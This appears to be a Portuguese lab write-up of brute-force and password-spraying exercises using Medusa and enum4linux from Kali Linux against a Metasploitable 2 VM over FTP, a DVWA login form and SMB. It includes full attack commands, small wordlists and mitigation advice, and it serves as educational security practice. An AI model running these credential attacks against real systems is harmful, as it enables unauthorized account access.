Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Aviso: Todos os testes deste repositório foram realizados exclusivamente em ambiente virtualizado e isolado para fins educacionais.

1. Objetivo
O objetivo deste laboratório foi simular ataques de força bruta (*brute force*) utilizando a ferramenta Medusa no Kali Linux em 3 cenários diferentes: FTP, uma página web (DVWA) e SMB.

2. Configuração do Ambiente
- Virtualizador: VirtualBox (rede *Host-Only*)
- Máquina Atacante: Kali Linux
- Máquina Alvo: Metasploitable 2 (IP: `192.168.56.101`)

3. Wordlists Utilizadas
As seguintes listas foram utilizadas nos cenários de teste:
- `wordlists/users.txt` — lista de usuários gerada com `echo -e` para os testes iniciais.
- `wordlists/pass.txt` — lista de senhas gerada com `echo -e` para os testes iniciais.
- `wordlists/smb_users.txt` — lista de usuários utilizada no cenário de SMB.
- `wordlists/senhas_spray.txt` — lista de senhas utilizada no *password spraying* em SMB.

4. Cenários Executados

4.1 Força Bruta em FTP
- Comando utilizado:


echo -e "user\nmsfadmin\nadmin\nservice" > users.txt
echo -e "password\nmsfadmin\n123456\nquerty" > pass.txt
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

- Validação de acesso: Foi apresentada a combinação que garantiu acesso à conta no computador alvo.

4.2 Formulário Web (DVWA)
- Análise prévia: Indo à página web do DVWA, inspecionei e vi que havia 3 seções (`user`, `password` e `Login`) e também uma mensagem de erro quando o login falhava.
- Comando utilizado:

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6

- Validação de acesso: Foi apresentada a combinação certa e, testando lá na página web, ela me deu acesso.

4.3 Password Spraying em SMB
- Enumeração de usuários: Usando o comando `enum4linux`, foi possível listar todos os usuários da máquina alvo, e essa lista foi guardada em um arquivo `.txt` para ser usada.
- Comando de Password Spraying:

enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\nmsfadmin\n123456\nWelcome123" > senhas_spray.txt
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

- Validação de acesso: O resultado que deu sucesso foi o mesmo usuário e senha usados para fazer login na máquina alvo.

5. Recomendações de Mitigação
- Uso de senhas fortes e seguras: Em todos os cenários testados, senhas longas e bem elaboradas impediriam que ataques simples de dicionário ou força bruta tivessem sucesso.
- Autenticação Multifator (2FA / MFA): Mesmo que um atacante consiga descobrir a senha, o segundo fator de autenticação impede o acesso aos dados.

6. Aprendizados
Neste laboratório, aprendi sobre Kali Linux e Medusa, usando os comandos com mais confiança, e aprendi que nem sempre é preciso ser um profissional para poder acessar a conta ou hackear alguém.
